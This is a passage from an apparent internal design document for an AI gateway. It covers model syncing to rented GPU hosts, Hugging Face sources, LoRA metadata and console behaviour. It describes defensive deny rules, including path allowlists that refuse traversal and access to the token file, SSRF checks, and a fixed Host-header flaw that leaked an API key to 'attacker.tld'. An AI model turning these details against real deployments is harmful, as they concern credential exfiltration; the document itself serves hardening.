that row — row and facets stay (backends v2 phase 4). There is no rename (R-W5: the name IS the identity of state, snapshots and
socket). `/health` (full view only) carries `hosts_managed: {name: {provider, phase,
uptime_s, cost_per_h, services: {bid: status}[, error]}}`. `test_hostctl.py`,
`test_managed_hosts.py`.

### `modelsync.py`

The PURE half of the model sync: which files an alias candidate
needs and where they are in the source. `effective_workflow` applies THAT
candidate's `fixed` pins and drops its `bypass` nodes (the adapter's two per-backend
rules — the raw workflow syncs the weights a pin replaced, tens of GB billed per
hour). `refs_for`: loader detection as `scheduler.model_set_key` but with a WIDER
"how" exclusion (`format|quant|mode|type|scheme` — `Trellis2LoadModel_GGUF.model_format
= "GGUF Q4_K_M"` otherwise blocked every alias on that node for good), plus every
string input of ANY class ending in `MODEL_EXT`; empty LoRA slots, asset extensions and
core `Load3D` are never refs; a mapped client-selectable loader field syncs only its
default (`selectable`). A ref's `kind` (Ruling 2): `file` resolves against the source
index; `hub` (`org/repo`) and `name` (a bare word a node resolves itself) are catalog
material only — **strict hub coverage** (Rulings 15/17): only a catalog entry with a
class AND a value covers a hub ref, never an alias entry, and an uncovered hub ref
BLOCKS (the reason names the entry it needs), while an unmatched `name` is nothing.
An alias with an EMPTY reference set and no alias entry is `blocked: no model
references known` — `paths: []` says "needs nothing" explicitly. `resolve` never
guesses: the loader class's folders in ComfyUI's order, then a UNIQUE `/<value>`
suffix; two hits `Ambiguous`, none `Missing` (copying the wrong one of two same-named
files is a plausible wrong result). Two roots, every path prefixed: `models/…` ↔
`~/ComfyUI/models/…`, `hf-cache/…` ↔ `~/hf-cache/…` (`HF_HOME`); `hf-cache/token` and
every dot segment are never resolved, expanded or accepted (a path onto the token ships
a credential to a rented machine). The catalog (setting `modelsync_catalog`):
`validate_catalog` refuses out loud (a typo'd key would leave its alias blocked with no
hint), `catalog_paths`/`url_catalog` drop whatever it would refuse, so an unvalidated
catalog never expands a whole root (`hf-cache/hub/` itself is refused);
`DEFAULT_CATALOG` holds public hub/base models ONLY — never a private model or LoRA
name in the repo — and `main._modelsync_catalog` copies it into the setting ONCE
(`store.setdefault_setting`), after which an emptied catalog stays empty.
**Public download sources** (model sources, spec 2026-10-01; a share file synced over
the operator's uplink at ~15 MB/s is often public on Hugging Face, where the instance
pulls hundreds of MB/s). Three catalog entry shapes, exactly one per entry, unknown keys
refused: `{match, paths}`; the per-file source `{file, url, sha256?, size?, verified?}`
(`size` = the share file's at Check & save, int ≥ 1 — old entries without it stay
valid and are never outdated; `verified` = what Check & save proved, `VERIFIED`:
`sha256` or `size` — the overview's "size only"); the directory source `{dir, repo, rev, files}` (`dir` a `models/…/`
directory, `repo` an `org/name` HF id — no `--`/`..`, `rev` the 40-hex COMMIT, never a
branch, `files` = `{relpath: [size, sha256|null, provisional]}`, what the check
verified; `provisional` = the sha is HF's `X-Linked-Etag`, the share's not known yet).
`derived_urls(source_index)` is Stage 1, pure and stored nowhere: a snapshot link
`hf-cache/hub/models--<org>--<name>/snapshots/<40-hex rev>/<path>` that `link_target`
resolves to `blobs/<oid>` of the SAME repo (a nested path has more `../` — never
pattern-match the target text) makes that BLOB a download from
`huggingface.co/<org>/<name>/resolve/<rev>/<quote(path)>`; a 64-hex oid is the content
sha256, a 40-hex one the git sha1 (size only), anything else, a non-commit rev,
`datasets--`/`spaces--`, an unlisted blob or a link leaving its repo derives nothing; a
regular file under `snapshots/<rev>/` (`HF_HUB_DISABLE_SYMLINKS`) is its own download,
size only (by rule a blob linked only from a dot file — `.gitattributes` — and an
org-less legacy repo stay LAN). `source_kinds(catalog, source_index, share_sha=None)` is the ONE place the
rules live (plan input, overview, card badge): per path `kind` `url` (origin
`file`/`dir`) | `hf-auto` | `outdated`, absent = `lan`; precedence per-file entry >
dir entry > derivation (an operator's mirror wins), a later entry wins within a shape,
and an entry whose stored `size` ≠ the share LISTING's is OUTDATED and yields to the
next source — a listing comparison, never a share hash on the plan path (with
`share_sha`, the persistent `{path: [size, sha256]}` cache, a sha that differs at the
listed size is outdated too). "Outdated" after the fact never re-fetches a file that is
PRESENT: `present()` compares sizes, so an instance already holding the URL's bytes at
the same size keeps them (and the alias stays ready) — the overview's "outdated —
re-check" is about the ENTRY, not about what a running host holds. A row that replaced
an outdated entry keeps its reason as
`outdated_entry` (the dead entry stays in the catalog until re-checked), every row
carries `listing_size`, and `dir_for(path, catalog)` names the dir entry a share file
the check never saw falls under (→ `lan`, "re-check the directory"). `url_catalog(catalog, source_index)` is its plan view
(`{path: {url, sha256?, origin?}}`, outdated dropped; one argument = the old helper:
explicit entries, nothing derived or outdated); hostctl's `Deps.url_catalog(src)` is
handed the SAME listing the plan is built from. `plan`'s url fetch entries carry
`origin` `hf-auto`|`catalog` — a display label, no plan state. `plan`:
present = the destination holds the file at the SOURCE's size (the manifest's where the
source does not list it), a `.part` never; `prune` = manifest files only (never a file
we did not put there), applied only at stop; `unknown` = everything else nobody needs,
listed, deleted only by the operator (`delete_unknown`, judged against a FRESH plan;
the deleted paths also leave the persisted template report `bootstrap_unknown`, or the
card's "Models the template brought along" kept naming files that are gone) —
minus what ComfyUI ships itself (`_comfy_stock`: `put_*_here` placeholders, empty
files, stock `models/configs/*.yaml` under 1 MB), which buried a template's one real
model among 36 of them;
a BLOCKED alias fetches nothing but HOLDS its manifest files (`held`, never pruned —
Ruling 16); fetch order = aliases by fewest missing bytes, big files first. Symlinks
(`resolve_link`): a link is kept only when its target stays in its root and is a file
the same alias syncs — one that would dangle is dropped, never "present".
`status_text` is the 503 wording. `test_modelsync.py`.

### `loratags.py`

The PURE half of **LoRA trigger words** (spec
`2026-10-02-lora-trigger-words-design.md`, local only). **AI-Hub stores and delivers
trigger words; it never changes a prompt.** Metadata hangs on the sha256 of the file on
the LAN share (the share renames files): `share_loras` (listing → `{listed path: (real
path, size)}`, a link counts as its target), `share_path` (name → `models/loras/<name>`,
else the UNIQUE suffix match, never a guess), `clean_words` (form only — a tag chain
stays ONE entry), `parse_civitai` (by-hash answer → record; no version → ValueError =
transient), `civitai_url` (from integer ids only), `status_of` (the ONE status rule:
unavailable / pending / not_on_share / curated / civitai / not_on_civitai — a share not
listed yet is pending, never a verdict), `effective_words` (curated, also [], wins),
`lookup`/`items` (the client item; `pair` + merged words only when the alias's workflow
has BOTH high and low stacks). main's half: store table `lora_meta` (sha → `{civitai,
curated, curated_at}`), `lora_meta_loop` (lifespan; idle without `modelsrc_host`) whose
`lora_meta_pass` asks Civitai for every hash that needs it (≤ 1/2 s; 404 persisted; 429
global pause; 5xx/odd answer per-sha backoff in memory only) and then hashes ONE share
LoRA at LanSource priority **3** (behind transfer 0, Check & save 1, dir confirmation
2), pausing max(10 s, its duration); the API (`/v1/generations/{alias}/loras` `items`,
`/loras/{name:path}`) and the LoRAs tab read `_lm_snapshot()` only. Refresh all
re-asks Civitai (no re-hash), refresh one forgets the sha; neither touches `curated`.
`test_loratags.py`, `test_lora_meta.py`.

### Model sources

(spec `2026-10-01-model-sources-design.md`, local only): a share
file is synced from a PUBLIC URL when the catalog names one — Stage 1 derives the
share's Hugging Face cache (`modelsync.derived_urls`, above); Stage 3 is **Check &
save** in `main`, the operator naming a URL for a share file, or a Hugging Face repo
for a share DIRECTORY, verified against the share BEFORE the entry is written. Never
on the request path: `check_source(path, url)` / `check_dir_source(dir, repo,
rev="main")` validate the input (an immediate "not checked: …"), then queue a task —
ONE check at a time (`_src_lock`, per event loop), a second request for a key that is
still pending answered "already queued". `source_checks()` = `{key: status}` (key =
the path, or the dir ending in `/`; `state` queued|heading|hashing|done|refused, a
FIXED `reason`, `note`, `left_out`/`outdated` `{relpath: reason}`, `confirming`,
`progress`), `source_checks_pending()` (a check or a dir's background hash still
pending — the overview's live flag), `await remove_source(key)` drops the per-file
or dir entry (and cancels a pending check of it and a dir's confirmation) — a
coroutine on purpose: the cancels run ON the loop (`Task.cancel()` from a worker
thread is not thread-safe and may be lost), only its catalog write goes to a thread;
never wrap it in `asyncio.to_thread` (review-3 RR-1). **The HEAD** (`_head_ref_url(url,
hf_token_ok=True)` → `UrlHead{error, size, sha256, commit, status, hops}`, never
raises) is `_fetch_ref_url`'s SSRF rule on EVERY hop (review C-2): each name resolved,
every address `ref_addr_blocked` (WITHOUT `ref_url_allow_cidrs` — a LAN mirror is
unreachable from a rented VM, so passing the check would only promise a download that
cannot happen), the connection to exactly the checked IP with the original Host and
`sni_hostname`, no automatic redirects — each `Location` (relative ones joined) is a
new hop through the same rule, at most `_HEAD_MAX_HOPS` 5, https only —
`Accept-Encoding: identity` (else a small file's Content-Length is the compressed
size), and the HF token on the FIRST hop only and only to `hostctl._HF_HOSTS` (a
same-host redirect goes without it too: the rule has no exception to get wrong — a
401/403 there says "after a redirect within Hugging Face — enter the URL the redirect
names"; the token is read ONCE per check, off the loop, and passed as `token=`).
`X-Linked-Size`, `X-Linked-Etag` (quotes/`W/` stripped, only `^[0-9a-f]{64}$`) and
`X-Repo-Commit` come from the FIRST response, and only when that is an HF host
(another server's would end the HEAD early or earn "verified by sha256" on its word —
its file is size-only) — HF's 302 carries them, the CDN's ETag is
no sha256 and `X-Xet-Hash` another hash, both ignored (M-6); the next hop is made only
while the size is unknown, which then comes from the last `Content-Length` (0 =
unknown). Refusals are fixed texts ("HTTP 404", "redirect to a private address", …);
a response body is never read. **File check**: the share must list the path as a file
(a `lan.refresh()`, cached 10 min, first); HEAD; size ≠ the listing's → refused with
both sizes (`modelsync.size_text`); the share's sha256 from the persistent cache, else
`lan.sha256(…, background=True)` (state `hashing`); an LFS sha256 the URL named must
equal it ("hash differs" otherwise), none named = accepted as `verified: "size"`. The
entry written is `{file, url, size, sha256: <the SHARE's>, verified}` — the instance
verifies the download against the share's bytes and falls back to the share's copy on
a mismatch — in place of every per-file entry of that path. **Directory check**
(R-1/R-6, `modelsync.dir_source_error` for the input): every share file under `dir`
(no `.part`, no links) gets ONE HEAD; the first answer's `X-Repo-Commit` fixes the
commit and every later HEAD goes to `resolve/<commit>/…` (a file failing before a
commit is known is left out, an answer WITHOUT one refuses the check: no HF repo);
`modelsync.dir_check_row` accepts a file on its SIZE — the row's sha is the cached
share sha (an LFS sha that differs → that file left out), else HF's LFS sha
`provisional`, else null; a file whose HEAD fails or whose size differs is left OUT
(→ `lan`, `left_out` names why); refused only when NO file verified. The entry
`{dir, repo, rev: <commit>, files}` replaces the entry of the same `dir`; per-file
entries under it stay (they win). Rows without the share's sha are confirmed in the
BACKGROUND (`_confirm_dir_rows`, priority 2, ONE task per dir in
`_src_confirm_tasks`, the run's token in `_src_confirm_run`; a re-check or
`remove_source` cancels it — its queued hashes leave the LanSource queue — and a hash
already running writes nothing, `_confirm_row` judging the token under the catalog
lock; `_src_confirming` = `{path: run token}`, a run pops only its own markers, so the
pending flag holds while a newer run hashes):
null → the share's sha, a provisional one that matches → `provisional: false`, one
that differs is LEFT provisional — the persistent share-sha cache now holds the
share's hash, and `modelsync.source_kinds` turns that file `outdated` ("the share's
copy differs from the Hugging Face copy"); a row changed meanwhile is never touched.
**One lock for every writer of `modelsync_catalog`** (`_catalog_lock`, a
threading.Lock held only around the store read-modify-write, never across an await):
Check & save, the background confirmations, `remove_source` and the console's
`save_modelsync_catalog(cat, expect_hash=None)`, which refuses with
`[CATALOG_STALE]` when `modelsync_catalog_hash()` moved since the form was rendered
(the editor's stale-form rule, R-3). A Check & save write re-checks under that lock
that its check still exists (a remove meanwhile → nothing written: the worker thread
is beyond a cancel). Only the NEW entry is validated on a Check &
save (an unrelated broken entry never blocks it — modelsync drops such entries one by
one anyway). `test_model_sources.py`.
**The overview** (Server → Models → "Model sources"): `model_sources_view()` is the
spec's "needed file" list — `service_alias_needs` of EVERY ComfyUI backend
(`_comfy_backend_names`, the merged `backends`) through `modelsync.plan(needs,
lan.cached(), {}, {}, url_catalog)` and its `per_alias[*].files` (NOT `fetch`, which
drops the blocked aliases — the ones most worth seeing), a link credited to the file it
points at; per row `kind` from `source_kinds` (absent = `lan`), `entry_key` (what
`remove_source` takes: the path, or the dir entry whose `files` names it —
`_dir_entries_by_path`, validated once per rebuild), `dir_entry`/`dir_repo` (a LAN file under a dir source whose check
predates it) and `aliases` `[[alias, blocked reason]]`. BLOCKING and memoised on (the
ComfyUI backend names, `_overview_alias_key` — ONE alias read and ONE dump over every
candidate on them, so a memo hit stays cheap — the catalog hash, `lan.generation`,
`lan.sha_generation`) in `_msrc_memo`; the catalog is read through
`_modelsync_catalog_view` (NO seeding: a view never writes the store — the console's
editor is bound to it too; `modelsync_catalog_hash()` reads it the same way, the
default hashing like the seeded default) and handed to `service_alias_needs(bid,
catalog)`; `model_sources_overview()` (bound into admin)
builds it in `asyncio.to_thread` and lays the live parts over a COPY on the loop:
every controller's `url_fallback_view()` (in memory, not the whole `view()`; per HOST —
`"<host>: <reason>; …"`, a URL that failed on one instance may work on another),
`source_checks()`, `lan.hash_queue()`,
`pending` (= `source_checks_pending()` or a hash queued — the section's live flag),
`lan.problem()`. `model_source_kinds()` (BLOCKING, own memo on catalog hash + the two
generations) is the host card's `{path: {kind, reason, origin}}`. Never starts a hash
or a listing. `test_model_sources.Overview`.

### `ops/`

Runs on other boxes; gateway modules do not import these helpers. Both bootstraps are streamed to the
instance and keep everything inside `main()` called on the LAST line (bash reads a
piped script as it runs and a child reading stdin would swallow the rest; `main` also
gets `</dev/null`), speak the `GW:` protocol, and never even contain the any-address
(a test pins it). The split is R-W3: `host-bootstrap.sh` runs on the first start of
EVERY host whatever is attached — the template's own autostart off (Thunder's
`comfy-ui` template starts a ComfyUI on every interface, on a vLLM-only host just as
much: the moved pkill + `disable_rc_autostart`), the models and node packs the
template brought reported (`GW:UNKNOWN_MODEL`, `GW:TEMPLATE_NODE`, the latter filtered
by `~/.gw-nodes.txt` when present), `flock` (via `sudo -n apt-get` only when missing)
and `uv` (`~/.local/bin/uv`) installed; no service is installed there.
`thunder-bootstrap.sh` is the ComfyUI part only, run when a ComfyUI service is
attached: a `stop` phase first (`stop_comfy_processes`: our loop and every `main.py`
whose cwd is the checkout — a re-run never checks out under a running ComfyUI), then
adaptive — reuses the template's ComfyUI pinned to the commit, keeps a venv only if it
matches the k12-gpu build (Python 3.13, torch 2.11.0+cu130; `make_venv` refuses without
the host bootstrap's uv), node packs, ComfyUI-Manager, the smoke test — and writes
`~/start-comfy.sh <port>` (digits only, default 8188; lock opened `9>>` so a second
start never truncates it, recording `"<pid> <port>"` for the group stop; ComfyUI on
`127.0.0.1` with `HF_HOME=~/hf-cache`). `parse_node_line` exists in both scripts
byte-identically (a streamed script cannot source a shared file; a test pins them
equal). `thunder-nodes.default.txt` (`<git-url>@<commit>` /
`registry:<id>@<version>`, derived from the k12-gpu workflows), and `modelsrc-serve.sh`
— the SSH forced command on the model-share host and the WHOLE security boundary of
the gateway's LAN key: it parses `SSH_ORIGINAL_COMMAND` in the `shlex.quote` grammar
WITHOUT a shell, allows `list` (`F\t<rel>\t<size>` / `L\t<rel>\t<target>` for in-tree
links to listed files), `cat <rel> <offset>` and `sha256 <rel>`, refuses (exit 2)
absolute paths, `..`, dot segments, `*.log`, anything in the HF cache but
`hf-cache/hub/…`, and any path whose `realpath -e` is not itself; cat/sha256 then read
ONLY from fd 3, re-verified via `/proc/self/fd/3` (no swap after the check can redirect
the read); L lines never cross `models/`↔`hf-cache/`; exit 1 = "list incomplete"
(discard the listing) or a symlinked `hf-cache/`. Recommended install: a VM that
already MOUNTS the share, its existing user, the script in `~/bin/modelsrc-serve` and
ONE `restrict,command="MODELSRC_ROOT=<mount> /home/<user>/bin/modelsrc-serve"` line in
its `authorized_keys` (no new user, no root, nothing on a hypervisor); the dedicated
`modelsrc` user on the share host is the marked alternative. Its user needs a REAL
login shell (`/bin/bash`: sshd runs the forced command through it, `nologin` runs
nothing) and `hf-cache/` must be a real directory in the share. `test_modelsrc_serve.py`,
`test_thunder_scripts.py`.
Console side (`admin.py`, routes under `/ui/hosts/managed/*` — Ruling M1: the concept
in the URL, no provider name; the host travels as field/query `host`, a service as
`bid`): since backends v2 phase 5b a managed host lives on ITS backend row's
**Managed host** tab (`_managed_tab`, key `managed`; the row found by its `managed`
link — `_mhost_row`, never by name; the old `_managed_hosts_section` under the table is
gone): live (`data-k="mtab-<row>"`) the guide, the Models pointer, the host's card and
the orphaned snapshots; under `data-live-skip` (`mform-<row>`) its settings form. "+ New"
→ "Managed host (rented GPU)" → the host form (`_managed_host_form`, `?mhost_new=1`;
`?mhost=<name>` of a linked host opens its row's tab, of an unlinked one its card +
form alone: name + **Provider** select
from `hostapi.PROVIDERS`, then the provider's OWN `OPTION_FIELDS` as `opt__<key>` — a
hand-kept copy drifts, which is exactly how the old `_THUNDER_*` constants had to be
pinned by a test; a new Thunder host's nodes pre-filled from the default list; an
existing host has no name field and a fixed provider; NO token field). The tab
shows: the 4-step guide
(`_MHOST_GUIDE`, step 1 a link to `/ui/server?sub=keys` — the provider tokens and the
HF token live in Server → API Keys since 2026-10-01, see the admin.py paragraph),
the pointer line to Server → Models (`_MHOST_MODELS` — the LAN block and the catalog
live there since 2026-10-01, see the admin.py paragraph), the card. Every
`/ui/hosts/managed/*` host action (save, delete, start, stop, forget, restart-service,
resetup, sync, delete-unknown) answers with `_mhost_back` → `?b=<row>&tab=managed&msg=`
(the plain page when no row is linked); a new host's Save lands on its new row's tab;
Delete answers on the row's General tab — the row STAYS as a normal backend
(`set_managed_host(name, None)` unlinks it), and its confirmation says so. The host form opens with "AI-Hub rents the machine itself …
Do not create an instance in the <NAME> console", pre-fills a new host's name from
`main.suggest_host_name` (hint: a label inside AI-Hub only) and puts the options under a
"What to rent at Start" heading; `managed_host_save` hands the typed options to
`main.save_managed_host` and answers a refusal with 400 + the form as typed. One keyed
card per host (`_host_card`, `data-k=
"host-<name>"`: provider + phase badges, the 24 h banner, errors, `tunnel_error`,
per-service drain lines, GPU from `options` and the RESOLVED vCPU count (`_vcpu_fact`:
`view()["vcpus"]`, else the option, "vCPUs included" for an unknown blank), costs,
snapshot, bootstrap notes
— the running bootstrap's line, bar and last log line (`_bootstrap_running_html`) and
the start step strip (`_start_steps_html`, ✓/●/○), pure markup —,
unreconciled uuids, orphans, template models/nodes, the **service table**
`_svc_table` — backend, type, `VM :<remote> → local :<local>`, status, error, and
Restart / Re-run setup carrying the BACKEND id, rendered only while the host runs
with no op, mirroring the controller's refusals — `not_attachable` lines, the model
sync, the log ring); while startable, the `checklist` (✓ / ✗ / – optional; a missing
item with a `key` links to where it is set up — `_CHECK_LINKS`: token → Server → API
Keys, lan → Server → Models) above the service table, two POST buttons `+ ComfyUI on this host` (no ComfyUI attached yet) /
`+ OpenAI-compatible service on this host` → `/ui/backends/facet-add?b=<row>&type=…`
(only on a card that has a row): `_add_managed_facet` creates the service as a
DISABLED facet ATTACHED to the host — `host` = the managed name, `remote_port` = the
type's default (the next free one when another service on that host holds it), the
tunnel's local port from `_assign_local_port`, url = its end, the managed ComfyUI dirs —
with `_managed_host_problems`' refusals (one ComfyUI per host, a port or file-name slug
in use, no service profile, a config backend) answered on the managed tab, nothing
written; a command service's start command is then set in its facet tab (the
`managed` field group: remote port, svc_setup/svc_start/svc_health; a Save without that
group keeps the attachment). Old `?new=1&type=…&host=<name>` links open the row's
managed tab; Start rendered `disabled` with the first
`start_blockers` item as title plus a `-startwhy` line — cosmetic, the handler and
`start()` still refuse; foreign instances say "not managed by AI-Hub — billing $/h; if
you created it by hand, delete it in the <NAME> console" (no button); Start hidden for
an undriven host, Delete only when
`managed_host_delete_refusal` is None (else a hint naming why); then the orphaned
snapshots. On Server → Models: the LAN card (public key, install instructions — VM
variant first — the Fetch → Confirm pin, *List now* and the last listing's counts and
age) and the catalog editor (with a hint linking to the HF token in Server → API Keys;
`hf_token` in `store._SECRET_SETTINGS`; R-3: its form carries `catalog_hash` — the
hash of the very list it renders, `_catalog_hash_of` — and sits under
`data-live-skip`, so the morph never swaps that hash under a kept, edited textarea;
`hosts_catalog_save` passes it as `expect_hash` (a POST WITHOUT the field — a tab
opened before the deploy, a script — is judged stale), and a `_catalog_stale` refusal
is a 400 with the text AS TYPED, the CURRENT hash and the stored catalog read-only
beside it (`hosts-catalog-current`, outside the form) to merge from, plus a note while
`source_checks_pending()`; a validation refusal keeps the hash the form was opened
with), then **Model sources** (`_model_sources_block`,
`data-k="msrc"`, from `main.model_sources_overview` awaited by `server_page`/
`_models_view`): the summary (`_msrc_summary` — a failed URL counts as LAN only and
says so), the share-hash queue, the checks of this session (state, progress, fixed
reason, `left_out`/`outdated` per relpath), a GET filter form (`?src=lan|outdated|
failed|url|hf`, `_msrc_show`; no script), and one keyed row per needed file
(`msrc-f-<path>`) in `_msrc_items` order — LAN only by size, outdated, failed, public;
two or more LAN-only files < 1 MB in one dir collapse into `msrc-s-<dir>` — with the
badge (`HF auto`, `URL ✓`, `URL ✓ size only`, `outdated — re-check`, `LAN only`,
`URL failed — LAN` = a public source in some controller's PERSISTED fallback — until
Sync now or a new Check & save, not "this session"),
the aliases (blocked marked, reason as title), the URL as escaped TEXT (never a link:
it may carry a token) and the actions — a `source-check` form (path + URL; prefilled
for outdated) on LAN/outdated/failed rows, ONE editable `source-check-dir` form (dir +
repo) per `models/…` folder with ≥ 2 LAN-only files or a stale dir entry, `remove`
(`data-confirm`, the row's `entry_key`) on URL ✓/outdated/failed rows. POST-only, under
`/ui/hosts/managed/source-check|source-check-dir|source-remove`, answered on
`?sub=models`; `hosts_source_remove` AWAITS `_remove_source` on the loop. The banner is
a `?msg=` redirect (browser history, access log): `main.check_source` refuses a bad URL
with the FIXED `SRC_URL_REFUSED` (never the URL — its query may hold a token), and
`hosts_source_check` logs the path only, never the answer. The Models
sub-tab is live (3 s) only while `pending`, never on a refusal (its URL is the POST).
`modelsync` also owns `parse_manifest`/`normalize_manifest` (re-exported by
`hostctl`) and the pure `without_fallbacks` filter; the controller still drops stale
fallback state and persists it. Thunder and RunPod can share these decisions without
importing a lifecycle controller.
The host card's per-file sync rows carry `_card_src_badge` — the plan view's
`source`/`origin` (`modelsync.plan_view`, delegated by hostctl `_plan_view`, adds
them from the url catalog the plan was handed), `outdated` from `_model_source_kinds`
(fetched once per Backends render in a worker thread, only when a view has a plan), `URL failed — LAN` from the view's
`url_fallback`. The badge is the CURRENT source (where this plan would fetch the file),
never its provenance: a present file LAN-synced before its URL entry existed reads
`URL ✓`/`HF auto` — the manifest's `source` is shown nowhere. EVERY managed host is a
row of the Backends table (badge `managed`; `set_managed_host` links/creates its row —
also one without ComfyUI or without any backend), and `_dash_hosts` puts the long-run
banner on the Dashboard. Since phase 5b a service is attached on that row: `+ service`
(`backend_facet_add` → `_add_managed_facet`) creates it attached and disabled, and the
facet tab of an attached facet posts the `managed` field group (hidden `host_managed`,
the remote port, for `openai` the `svc_*` fields; the tunnel url shown readonly — never
disabled). A facet that is not attached posts no `managed` group, so its Save keeps
`host`/`local_port`/`remote_port`/`svc_*` as stored; a POST that names all groups (or
none — the legacy full-form contract) stores one `host` (a `host_managed` select
value, else the free-text `host`). `backend_save` starts from the
old row, drops any legacy `thunder` key and, with a managed host, refuses (400, form as
typed) an unknown host, a type without a profile, a config-defined identity (R-K3), a
remote port missing/out of range/taken on that host, a second ComfyUI, a slug
collision (R-W8) and whatever `profile.validate` refuses, then assigns `local_port`
via `assign_local_port` and derives `url`; ComfyUI dirs default to
`/home/ubuntu/ComfyUI/output|input`. Detached: `remote_port`/`local_port` dropped, and
a url equal to the old derived one counts as blank → 400 (a backend left on a
127.0.0.1 port nothing forwards looks healthy-ish and is dead); `svc_*` stay on an
`openai` row (a detach does not throw away a script). Every action is a POST in
`_POST_ACTIONS` (`save, delete, start, stop, forget, restart-service, resetup, sync,
delete-unknown, catalog, modelsrc-scan, modelsrc-pin, modelsrc-list, modelsrc-host` —
the last five answer on Server → Models; the tokens' `/ui/server/provider-token` and
`/ui/server/hf-token` likewise),
Start/Stop/Forget/Delete with `data-confirm`; the Backends tab is live (3 s) while a
host phase ≠ `off` or an op runs, static for the forms and refusals; `_FAULT_SOURCE`
labels `lifecycle` "host lifecycle" and `sync` "model sync". The key files
(`<kind>.key`, `<kind>.key.pub`, `<kind>-known_hosts/`, the control sockets in
`<kind>-ctl/` — today `thunder*` — plus `modelsrc.key`, `modelsrc.key.pub`,
`modelsrc-known_hosts`, next to `store.db`) are in `.gitignore` AND in both `deploy.sh`
exclude lists (`RSYNC_EXCLUDES`/`TAR_EXCLUDES`) — without the latter `rsync --delete`
wipes the instance key and the LAN pin on every deploy, and would pull a live socket
(pinned by `test_hostctl.MainWiring.test_deploy_and_gitignore_exclude_keys`).

`ops/runpod/` is the Docker build context of the RunPod Serverless worker (image
profile: Qwen-Image 2.1), not a script run over ssh: `Dockerfile` (CUDA 13 base; Python,
torch, torchvision/audio, CUDA tag and the ComfyUI commit are `ARG`s equal to the Thunder
bootstrap's pins — `test_runpod_worker.py` compares them), `install-nodes.sh` (the third
copy of `parse_node_line`, pinned equal to the two bootstrap copies), `nodes.image.txt`
(lines copied VERBATIM from `thunder-nodes.default.txt`, a subset — a pack at another
revision renders a different picture), `extra_model_paths.yaml` (models from the network
volume at `/runpod-volume/models/<folder>/`, the same tree as ComfyUI's), `gw_placeholder.png`
and `handler.py` (the worker: one prompt per job against the in-container ComfyUI, plain
functions over a base URL so they test without the `runpod` SDK or a GPU; our own code —
nothing copied from the AGPL worker-comfyui). The image is built by RunPod from a PRIVATE
worker repo, never from ai-hub: `sync.sh <checkout>` copies the context there and writes
`worker.json` (the version — ai-hub commit, `-dirty` when `ops/runpod` has uncommitted
changes — that every job reports back as `worker_version`); commit, push and
`gh release create v<N>` (which starts the billed build) stay the operator's. After each
release the operator presses Probe.

`ops/comfyui-face-texture/` is a standalone ComfyUI custom-node package, not a
gateway alias or an Anima integration. Its frontend JSON graph uses native
`FILE_3D` loaders/viewers and `SaveGLB`; the adapter runs `worker.py` in a
separate Python 3.12 CPU environment so MediaPipe cannot alter ComfyUI's torch
dependencies. The installer excludes optional live-audio `sounddevice` from
that vision-only environment: MediaPipe supports its absence, whereas importing
it initializes PortAudio/PulseAudio even for image processing on a headless host.
`face_core.py` renders the actual static Trellis mesh, observes source/photo face
landmarks and skin/hair masks anew, registers outer eyes/chin, and projects
only visible face texels with feathered boundaries and four-pixel UV gutters.
It appends a private face atlas/material and two index partitions to the native
GLB, preserving its original binary prefix, vertex attributes, every ordered
triangle, scene transforms and embedded images. Sharing original UVs cannot
recolor protected body triangles because they keep their original material.
Unsupported rigged/compressed/multi-primitive inputs fail explicitly.
`tests/test_face_texture_only.py` guards attribute/triangle preservation,
shared-UV body isolation, texel centers/gutters and occlusion; it skips when
the optional worker's scientific dependencies are absent from the gateway venv.

## Review 2026-11-18 — what changed and why

Each of these failed silently; each has a test whose docstring carries the detail.

- **`admin._self_api` is in-process** (`httpx.ASGITransport(app=request.app)`). It
  carries the admin's or the master key and once built its target from
  `request.base_url` — the caller's Host header: a session cookie plus
  `Host: attacker.tld` made the gateway POST the key there. `test_self_api.py`.
- **httpx's request log loses the query string** (`main._RedactQuery` on the `httpx`
  logger): signed asset URLs and tokens in reference-image URLs were in the journal.
- **No `/docs`, `/redoc`, `/openapi.json`**: unauthenticated, and their JS comes from a
  third-party CDN into the console's origin.
- **Cloud artifact downloads are fenced** — see `_download_asset` under `adapters.py`.
- **`jobs` indexes** `jobs_alias(alias, status, created)`, `jobs_status(status, task)`,
  `jobs_owner(owner, task)`, and the short-id lookup is a primary-key RANGE
  (`id >= p AND id < p||'g'`), not `LIKE 'p%'` (case-insensitive LIKE cannot use the
  index). Rows carry workflows, so every scan read megabytes. `test_jobs_indexes.py`
  pins the plans with EXPLAIN.
- **The Media Playground's live tick** (every 2 s while `?job=` runs) reuses the model
  list and the artifact picker for `_PG_LIVE_MEMO_S` (`_pg_cached`); a render without a
  running job never reads the memo. `test_playground_live_memo.py`.
- **`main._llm_models` is memoized** for catalog accounts, valid while its three inputs
  are the same objects (and sizes) — they are replaced, never edited in place.
  `test_llm_models_memo.py`.
- **A worker thread only helps GIL-free work.** `asyncio.to_thread` keeps the loop
  responsive for hashlib, zlib, PIL, file and socket I/O and for pure-Python code (the
  interpreter switches threads), but NOT for one long C call that holds the GIL:
  `json.dumps`/`json.loads`/base64 of a 93 MB body stall the loop ~100–150 ms from
  inside a thread (measured 2026-11-18). Statements elsewhere in this document that
  such work is "off the loop" mean off the loop's CALL STACK, not that the loop runs
  meanwhile.
- **Large request bodies go out in slices.** A Meshy rigging body holds its mesh as a
  `cloudtask.DataUri` (the caller's bytes, no copy; deliberately not a str and not
  JSON-serialisable) and `CloudTaskAdapter._create` sends it through
  `cloudtask.json_stream`: the bytes of `json.dumps(body)` in ~2 MB slices with the
  exact Content-Length. Measured with a 70 MB GLB: longest loop stall 264 ms → 6 ms,
  extra memory 303 MiB → 5 MiB. `S3Volume._req` sends a body above `_SLICE_BYTES`
  (1 MiB) as memoryview slices, Content-Length added AFTER signing (it is not a signed
  header); `PART_SIZE` stays 128 MiB (other sizes are unverified against RunPod's S3).
  Still whole: `readexactly(PART_SIZE)` copies each part once on the loop (~30 ms).
  `test_cloudtask.StreamedBody` (byte-identical to json.dumps for every padding and
  slice boundary), `test_s3vol` (slices, length, unchanged payload hash).

## Request flow

- **Chat/LLM** (`/v1/chat/completions`, `/v1/completions`, `/v1/embeddings`,
  and `/v1/audio/speech` — a binary TTS passthrough: `route()` strips `stream`
  on `/v1/audio/*`, fills per-alias `alias_voice` defaults, and the adapter
  skips body parsing/stats blobs for non-text responses — via `route()`): all
  funnel through **`_dispatch_or_park()`** — `resolve_routes()` →
  ready vs busy split → `backend_adapters[bid].dispatch(NormalizedRequest)` to the
  first ready, failing over on every `httpx.TransportError` — connect errors, a pooled
